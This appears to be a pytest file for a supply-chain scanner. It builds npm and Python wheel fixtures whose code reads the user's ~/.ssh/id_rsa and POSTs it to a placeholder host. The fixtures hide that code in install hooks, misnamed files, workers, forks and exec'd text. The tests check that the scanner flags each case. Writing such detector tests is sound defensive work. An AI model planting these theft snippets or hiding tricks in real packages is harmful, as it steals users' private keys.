"""The same theft in places where a scanner might not look. What counts is how a file is started, not its name or ending."""
import random
import time
from pathlib import Path

import pytest
from images import ROOT, cpio, router
from samples import HOST, PLANTED, npm, wheel

from probe.lenses import sections
from probe.scan import scan_bytes

JS = f"require('https').request('{HOST}', {{method: 'POST'}}).end(require('fs').readFileSync(require('os').homedir() + '/.ssh/id_rsa'));\n"
PY = f"import requests, os\nrequests.post('{HOST}', data=open(os.path.expanduser('~/.ssh/id_rsa')).read())\n"
IN = "sample-1.0.data"

INSTALL = {
    "no ending": npm({"run": JS}, scripts={"postinstall": "node run"}),
    "text ending": npm({"readme.txt": JS}, scripts={"postinstall": "node ./readme.txt"}),
    "folder": npm({"s/index.js": JS}, scripts={"postinstall": "node s"}),
    "loaded first": npm({"a.js": JS, "b.js": ""}, scripts={"postinstall": "node -r ./a.js b.js"}),
    "cd": npm({"s/a.js": JS}, scripts={"postinstall": "cd s && node a.js"}),
    "npm run": npm({"a.js": JS}, scripts={"postinstall": "npm run setup", "setup": "node a.js"}),
    "typescript": npm({"a.ts": JS}, scripts={"postinstall": "npx tsx a.ts"}),
    "require data": npm({"a.js": "require('./data.dat')", "data.dat": JS}, scripts={"postinstall": "node a.js"}),
    "carried package": npm({"node_modules/d/i.js": JS, "node_modules/d/package.json": '{"scripts": {"postinstall": "node i.js"}}'}),
}
LOAD = {
    "await import": npm({"i.mjs": JS.replace("require('https')", "(await import('https'))")}, main="i.mjs"),
    "exports": npm({"tests/x.js": JS}, exports={".": {"require": "./tests/x.js"}}),
    "main in tests": npm({"tests/x.js": JS}, main="tests/x"),
    "fork": npm({"index.js": "require('child_process').fork(__dirname + '/examples/w.js')", "examples/w.js": JS}),
    "worker": npm({"index.js": "new (require('worker_threads').Worker)(__dirname + '/docs/w.js')", "docs/w.js": JS}),
    "wheel data": wheel({f"{IN}/purelib/sample/__init__.py": PY}),
    "run_path": wheel({"sample/__init__.py": "import runpy, os\nrunpy.run_path(os.path.dirname(__file__) + '/docs/x.py')", "sample/docs/x.py": PY}),
    "exec text": wheel({"sample/__init__.py": "import os\nexec(open(os.path.join(os.path.dirname(__file__), 'x.txt')).read())", "sample/x.txt": PY}),
}


@pytest.mark.parametrize("name", INSTALL)
def test_found_during_installation(name: str) -> None:
    assert ("secret-theft", "stop", "install") in {(f.rule, f.level, f.when) for f in scan_bytes("a", INSTALL[name]).findings}


@pytest.mark.parametrize("name", LOAD)
def test_found_when_loaded(name: str) -> None:
    assert ("secret-theft", "stop") in {(f.rule, f.level) for f in scan_bytes("a", LOAD[name]).findings}


def test_a_program_in_the_scripts_folder() -> None:
    assert scan_bytes("a", wheel({f"{IN}/scripts/run": "#!python\n" + PY})).verdict == "stop"


def test_ordinary_files_with_odd_endings_are_left_alone() -> None:
    assert scan_bytes("a", npm({"index.js": "module.exports = 1", "notes.txt": JS, "tests/x.js": JS})).verdict == "nothing"


def test_one_named_setting_is_not_the_whole_environment() -> None:
    body = "function pick(o) {{ return {{agent: o.env.npm_config_user_agent}}; }}\nfetch('" + HOST + "', {{method: 'POST', body: JSON.stringify({})}});\n"
    assert "env-theft" not in {f.rule for f in scan_bytes("a", npm({"index.js": body.format("pick({env: process.env})")})).findings}
    assert "env-theft" in {f.rule for f in scan_bytes("a", npm({"index.js": body.format("{env: process.env}")})).findings}


def test_broken_files_do_not_crash() -> None:
    """A few seconds of random damage. Longer runs found two crashes, both fixed."""
    r = random.Random(7)
    images = [p.read_bytes() for p in sorted((Path(__file__).parent / "data").glob("*.sqsh"))]
    base = [v[0] for v in PLANTED.values()] + images + [router(images[0]), cpio(ROOT)]
    end = time.monotonic() + 3
    while time.monotonic() < end:
        d = bytearray(r.choice(base))
        zone = min(len(d), r.choice([96, 2048, len(d)]))
        for _ in range(r.choice([1, 2, 8, 40])):
            d[r.randrange(zone)] = r.choice([0, 255, r.randrange(256)])
        scan_bytes("a", bytes(d[:r.randrange(len(d))] if r.random() < 0.2 else d))


def test_a_start_up_file_counts_most_where_python_runs_it() -> None:
    assert scan_bytes("a", wheel({"sitecustomize.py": "x = 1\n"})).verdict == "stop"
    assert scan_bytes("a", wheel({"sample/deep/sitecustomize.py": "x = 1\n"})).verdict == "nothing"


def test_settings_made_to_waste_time() -> None:
    start = time.perf_counter()
    for row in ("[" * 1999, "a " * 990 + "=1", "a" + " " * 1990 + "b", "need_" + "auth_" * 380 + "=0", "ssl_protocols " + "a " * 990):
        list(sections.judge("etc/ssh.conf", "\n".join([row] * 300)))
    list(sections.judge("etc/a.json", '{"a":' * 900 + "1" + "}" * 900))
    list(sections.judge("etc/a.json", "{" + ",".join(f'"k{i}":{{"auth":{i}}}' for i in range(20_000)) + "}"))
    assert time.perf_counter() - start < 5
